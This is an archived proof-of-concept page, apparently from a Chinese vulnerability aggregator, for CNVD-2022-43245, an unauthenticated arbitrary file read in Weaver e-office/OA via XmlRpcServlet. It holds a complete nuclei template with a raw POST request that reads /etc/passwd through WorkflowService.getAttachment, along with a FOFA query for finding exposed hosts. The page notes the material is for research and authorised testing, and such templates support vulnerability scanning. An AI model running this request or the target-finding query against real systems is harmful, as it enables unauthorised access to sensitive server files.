---
title: 'CNVD-2022-43245: Weaver OA XmlRpcServlet - Arbitary File Read'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver OA XmlRpcServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-43245.yaml
biupoc_url: https://poc.biu.life/ti/COCJIF35B9UzYCh5nukEzXKZCU3wZ5pkcR94zmdb9IHyl8tI4hj3U-PTNJBOCSrBprg1w3b8BLiZyO9fbGfWSDY5zBM4KznEAG_GW77YzZnUm3wong
references:
- https://pentest-tools.com/vulnerabilities-exploits/weaver-oa-xmlrpcservlet-arbitary-file-read-cnvd-2022-43245_22878
- https://s4e.io/tools/e-office-arbitrary-file-read-cnvd-2022-43245
- https://juejin.cn/post/7317854227748339712
- https://stack.chaitin.com/vuldb/detail/dcd45217-0ba0-47bd-86f4-dde6733ca329
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://www.vulncheck.com/advisories/weaver-e-cology-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://blog.csdn.net/xiayu729100940/article/details/135205082
---

# CNVD-2022-43245: Weaver OA XmlRpcServlet - Arbitary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/COCJIF35B9UzYCh5nukEzXKZCU3wZ5pkcR94zmdb9IHyl8tI4hj3U-PTNJBOCSrBprg1w3b8BLiZyO9fbGfWSDY5zBM4KznEAG_GW77YzZnUm3wong) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver OA XmlRpcServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

e-office is a standard collaborative mobile office platform. Ltd. e-office has an arbitrary file reading vulnerability, which can be exploited by attackers to obtain sensitive information.fofa: app="泛微-协同办公OA"

## PoC

```yaml
id: CNVD-2022-43245

info:
  name: Weaver OA XmlRpcServlet - Arbitary File Read
  author: SleepingBag945
  severity: high
  description: |
    e-office is a standard collaborative mobile office platform. Ltd. e-office has an arbitrary file reading vulnerability, which can be exploited by attackers to obtain sensitive information.
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-office
    fofa-query: app="泛微-协同办公OA"
  tags: cnvd,cnvd2022,weaver,e-office,oa,lfi,vuln

http:
  - raw:
      - |
        POST /weaver/org.apache.xmlrpc.webserver.XmlRpcServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/xml

        <?xml version="1.0" encoding="UTF-8"?><methodCall>
        <methodName>WorkflowService.getAttachment</methodName>
        <params><param><value><string>/etc/passwd</string>
        </value></param></params></methodCall>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<methodResponse><params><param><value><base64>"

      - type: word
        part: header
        words:
          - "text/xml"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e8ca56e16c2205dd592fc44865a50e083a9f8603b7a44c9297415a71d588dff80220544ef578e091c99fa1308513277513e414420d5222ccea065e0a592b6594ada8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2022-43245-weaver-oa-xmlrpcservlet-arbitary-file-read.yaml`](../../pocs/2025/2025_cnvd-2022-43245-weaver-oa-xmlrpcservlet-arbitary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-43245.yaml
- https://pentest-tools.com/vulnerabilities-exploits/weaver-oa-xmlrpcservlet-arbitary-file-read-cnvd-2022-43245_22878
- https://s4e.io/tools/e-office-arbitrary-file-read-cnvd-2022-43245
- https://juejin.cn/post/7317854227748339712
- https://stack.chaitin.com/vuldb/detail/dcd45217-0ba0-47bd-86f4-dde6733ca329
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://www.vulncheck.com/advisories/weaver-e-cology-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://blog.csdn.net/xiayu729100940/article/details/135205082
